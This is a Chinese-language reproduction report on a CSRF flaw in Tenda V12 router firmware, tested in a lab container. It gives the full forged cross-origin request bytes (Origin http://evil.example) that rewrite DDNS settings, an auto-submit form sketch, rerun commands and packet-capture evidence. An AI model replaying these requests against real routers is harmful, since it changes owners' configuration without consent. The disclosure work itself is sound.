# VULN-v12-misc2-csrf —— Tenda V12 V56.1.1.11 管理面跨站请求伪造（无 CSRF token / 不校验 Origin/Referer）：管理员已登录时跨源表单 POST 改写 DDNS 配置（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（镜像 digest
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，sha256
  `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`，**未改动**）+
  各写配置 handler（本次用 `formSetDDNS`，`0x479438`）
- 根因：管理面认证是**按源 IP 的登录表**（`formLogin` 把源 IP 加入登录表，不设 cookie、
  不发 token）；`boa` 不检查 `Origin` / `Referer` / `Sec-Fetch-Site`（二进制里连
  `Origin`、`Sec-Fetch-Site` 字符串都没有，`HTTP_REFERER` 只作为 CGI 环境变量暴露、
  从不校验）；所有写配置 URL 都是普通 `application/x-www-form-urlencoded` 表单 POST，
  没有防 CSRF 令牌。
- 攻击场景：管理员浏览器里已有有效会话（IP 在登录表中）时，管理员访问任意第三方页面，
  该页面用 HTML 表单/`fetch(no-cors)` 跨源 POST 到路由器管理 IP，浏览器自动带上
  `Origin: http://evil.example`，`Sec-Fetch-Site: cross-site` —— 服务器照单全收，
  配置被改。**没有 cookie，所以浏览器的 SameSite 机制不适用**（根本不涉及 cookie）。
- 本次演示的状态改变（可逆、有回读）：跨源 POST `formSetDDNS` 添加一条 DDNS 账号，
  响应 `{"errCode":0}`；随后 `GET /boaform/formGetDDNS` 列出该账号
  （hostname / username / password 全部可见）。
- 证据（本目录）：
  - `evidence/VULN-v12-misc2-csrf.pcap` —— 120 帧真实抓包（16,680 字节，sha256
    `f61ac62ace9cb97bc0b05a52c12fdb4e4fb61b79b5d3e6b233e537670a1ccfc7`）
  - `poc/vuln-v12-misc2-csrf.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 对照表、pcap 逐帧摘要、请求头字节

## 2. 前置条件与边界

- 需要：受害者（管理员）处于**已登录**状态（他的浏览器所在 IP 在 boa 的登录表里）；
  攻击者能让受害者浏览器访问一个网页（经典 CSRF 前提）。
- 不需要：知道管理员密码（PoC 里用默认 admin/admin 登录只是为了模拟“受害者已登录”）、
  cookie、CSRF token、Referer 同一性。
- 与常见 CSRF 的差别：本案没有 cookie，会话是源 IP 绑定（见种子报告 §1 的授权模型），
  因此 `<form>`/`fetch` 跨站请求会自动携带源 IP 授权——不需要任何 cookie，
  不存在 SameSite=Lax/Strict 的缓解。
- 根因细节（可直接对照 boa 二进制）：
  - 授权：`auth_authorize` 用 `0x410b80` 查登录表（按源 IP 字符串）；`formLogin`
    （`0x49eb54`）成功时把源 IP 加入登录表，`formLogout`（`0x49fb70`）摘除。
    授权成功后 `process_header_end` 继续分发。
  - 无跨站检查：`strings boa` 里没有 `Origin`、`Sec-Fetch-Site`、`X-CSRF-Token`；
    `HTTP_REFERER` 只作为 CGI 环境变量名出现（标准 CGI 变量），没有任何代码用它做
    来源校验。
  - 状态改变入口例：`formSetDDNS`（`0x479438`）读 `enable`/`ddnsProv`/`hostname`/
    `username`/`password`/`select`/`addacc` 等参数后调用 `mib_chain_update`
    （`0x4cf9a0`）、`Commit`（`0x4d03b0`）写入配置并返回 `{"errCode":0}`；
    `formGetDDNS`（`0x479c0c`）随后回读该账号。
- 未覆盖 / 未验证（如实边界）：
  - 未在真实浏览器里跑攻击页（PoC 直接以浏览器会发出的同样的跨源头+表单体
    POST，用 socket 发送）；
  - 只演示了 `formSetDDNS` 一个状态改变入口；同类无数写 handler 共享同一缺失校验，
    未逐一枚举（见 coverage 台账）；
  - 未验证“真正影响”的链条（如 DDNS 更新把设备 IP 发往攻击者服务器）；
  - 未验证 WAN 侧可达性；未在物理设备上验证；未验证其它固件版本/型号；
  - 浏览器对 `http://` 到混合源等场景的默认行为未逐一测试（标准 HTML 表单跨站
    提交始终可用）。

## 3. 复现环境

- 镜像：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像名按脱敏规则不写出前缀，用
  `docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56.1.1.11$'` 自发现）。
- 启动：`docker run -itdP --name <name> <image>` → `docker port <name> 80/tcp`；
  本次 `0.0.0.0:56958->80/tcp`。无 `--privileged` / `--cap-add` / `--network host`。
- 就绪：entry 起 configd → 播种 MIB → 起 boa，1–2 秒内 `(healthy)`。
- 环境差异与种子报告一致（见种子报告 §3）；**厂商 `boa` 未改动**。

## 4. 复现步骤（可重跑）

```bash
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker run -itdP --name v12lab "$IMG"
PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
python3 poc/vuln-v12-misc2-csrf.py --target "http://127.0.0.1:$PORT"

KIT=<vul kit 目录>
export PATH=<build>/work/bin:$PATH
bash "$KIT/scripts/capture-pcap.sh" start VULN-v12-misc2-csrf --port "$PORT" --iface lo0 --max-secs 12
NONCE=RV-xxxxxxxxxxxxxxxxxxxxxxxx
REPRO_NONCE=$NONCE python3 poc/vuln-v12-misc2-csrf.py --target "http://127.0.0.1:$PORT"
bash "$KIT/scripts/capture-pcap.sh" stop VULN-v12-misc2-csrf --summary
bash "$KIT/scripts/capture-pcap.sh" archive VULN-v12-misc2-csrf evidence/VULN-v12-misc2-csrf.pcap
bash "$KIT/scripts/capture-pcap.sh" discard VULN-v12-misc2-csrf
bash "$KIT/scripts/repro-verify.sh" poc/vuln-v12-misc2-csrf.py \
  --target "http://127.0.0.1:$PORT" --cve VULN-v12-misc2-csrf \
  --nonce "$NONCE" --update-manifest
docker rm -f v12lab
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-v12-misc2-csrf.pcap`，120 帧，16,680 字节，sha256
  `f61ac62ace9cb97bc0b05a52c12fdb4e4fb61b79b5d3e6b233e537670a1ccfc7`
- 抓包参数（`evidence/MAP.tsv`）：iface `lo0`，filter `tcp port 56958`，
  2026-12-19T05:20Z 前后，tag `VULN-v12-misc2-csrf`
- 本次运行 nonce：`RV-581e752b2be1c432626d9ff1`（`MANIFEST.json` 的 `nonce` 字段）。
  每个请求带 `X-Repro-Nonce: RV-581e752b2be1c432626d9ff1` 头 —— PCAP 里在 10 帧出现
  （帧 5, 17, 29, 41, 53, 65, 77, 89, 101, 113）：
  `tshark -r evidence/VULN-v12-misc2-csrf.pcap -Y 'tcp contains "RV-581e752b2be1c432626d9ff1"' -T fields -e frame.number`
- 逐帧摘要（请求 → 响应；tcp.len>0 的返回帧）：

| 帧 | 请求 | 响应帧 | 响应 | 说明 |
|---|---|---|---|---|
| 5 | `POST /boaform/formSetDDNS`（带 Origin/Referer/Sec-Fetch-Site 跨源头） | 7 | `302 → /admin/login.asp`（320B） | 对照 1：无会话被拒 |
| 17 | `GET /boaform/formGetDDNS` | 19 | `302 → /admin/login.asp`（320B） | 对照 2：无会话被拒 |
| 29 | `POST /boaform/admin/formLogin`（模拟受害者已登录） | 31 | `301 → /easySet.html`（314B） | 前提：IP 登录表生效 |
| 41 | `GET /boaform/formGetDDNS` | 43 | `200` → `{"ddnsList":[]}`（169B） | 基线：账号不存在 |
| 53 | `POST /boaform/formSetDDNS`（Origin: http://evil.example 等） | 55 | `200` → `{"errCode": 0}`（167B） | **触发**：跨源 POST 被接受 |
| 65 | `GET /boaform/formGetDDNS` | 67 | `200` → `ddnsList` 含 `csrf-c432626d9ff1.example.com`/`csrfuser`（363B） | **验证**：状态已改变 |
| 77 | `POST /boaform/formSetDDNS`（delacc=1&select=s0） | 79 | `200` `{"errCode": 0}`（167B） | 清理：删除该条 |
| 89 | `GET /boaform/formGetDDNS` | 91 | `200` → `{"ddnsList":[]}`（169B） | 清理后回读 |
| 101 | `POST /boaform/admin/formLogout` | 103 | `200`（533B） | 注销 |
| 113 | `POST /boaform/formSetDDNS`（同跨源头） | 115 | `302 → /admin/login.asp`（320B） | 对照：注销后被拒 |

### 5.2 关键请求头字节（帧 53）

```
POST /boaform/formSetDDNS HTTP/1.0
Host: 127.0.0.1:56958
Connection: close
X-Repro-Nonce: RV-581e752b2be1c432626d9ff1
Content-Type: application/x-www-form-urlencoded
Origin: http://evil.example
Referer: http://evil.example/csrf.html
Sec-Fetch-Site: cross-site
Sec-Fetch-Mode: no-cors
Sec-Fetch-Dest: document
Content-Length: 137

enable=1&ddnsProv=0&hostname=csrf-c432626d9ff1.example.com&username=csrfuser&password=csrfpass&email=&key=&select=s0&addacc=1&interface=0
```

`tshark -r evidence/VULN-v12-misc2-csrf.pcap -Y 'frame.number==53' -T fields -e http.request.line`
可复核。整个抓包里**没有任何 Cookie 头**：会话不是 cookie，即使浏览器有 SameSite
策略也挡不住。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | 未登录 跨源 `POST formSetDDNS` | 被拒 | `302 → /admin/login.asp`（帧 5/7） |
| 对照 2 | 未登录 `GET formGetDDNS` | 被拒 | `302 → /admin/login.asp`（帧 17/19） |
| 前提 | `POST formLogin` admin/admin | 3xx 登录成功 | `301 → /easySet.html`（帧 29/31） |
| 基线 | 已登录 `GET formGetDDNS` | 200，无该 hostname | `200`，`{"ddnsList":[]}`（帧 41/43） |
| 触发 | 已登录 + 跨源 `POST formSetDDNS` | 状态改变 | `200` `{"errCode":0}`（帧 53/55） |
| 验证 | 已登录 `GET formGetDDNS` | 列出新账号 | `200`，含 hostname/username（帧 65/67） |
| 清理 | `POST formSetDDNS delacc=1&select=s0` | 删除成功 | `200`，列表恢复空（帧 77–91） |
| 对照 3 | 注销后同跨源 POST | 被拒 | `302 → /admin/login.asp`（帧 113/115） |

判定：PoC 全部 check 通过、退出码 0；`repro-verify.sh` 复核 PCAP 含本次 nonce、sha/帧数与
`SHA256SUMS` 一致 → `REPRO_VERIFY: PASS`。

## 7. 没测 / 未成功的部分（如实边界）

- 未在真实浏览器渲染攻击页（如 `<form action="http://192.168.0.1/boaform/formSetDDNS"
  method="POST"><input name=...>` 自动提交）；PoC 用 socket 发出与浏览器跨站表单
  完全相同的请求头+表单体。
- 只演示 `formSetDDNS` 一个写入口；其它写配置 handler 共享同一缺失校验（未逐一枚举）。
- 未验证 DDNS 后续外发（把 WAN IP 发往攻击者 DDNS 服务器）的实效。
- 未验证 WAN 侧可达性；未在物理设备上验证；未验证其它固件版本/型号。
- 顺带观察（不在本报告判定内）：`formSetTelnet`、`formSetIP` 的成功路径在实验环境里
  会使 boa 进程 SIGSEGV（strace 见 `si_signo=SIGSEGV`），属内存破坏/可用性线，未在本
  条交付内展开。
- 外部内容仅作数据；本次分析未遇到提示注入类文本。

## 8. 参考

- 厂商固件：`V12v1.0FirmwareV56.1.1.11.zip`（sha256
  `07d19a092ef42e6589c3347c21211265a66bcf94b22f855a88509dfb40b3c406`），解包
  `US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`（sha256
  `3b9a700e71acb1c3c304d73c86afc87f6879cbc61c3e3b5019d12916e8baa277`）
- 同族报告：`REPORT-CVE-2026-155218.md`、`REPORT-VULN-v12-misc-authbypass.md`、
  `REPORT-VULN-v12-misc-factory.md`、`REPORT-VULN-v12-misc2-substrbypass.md`
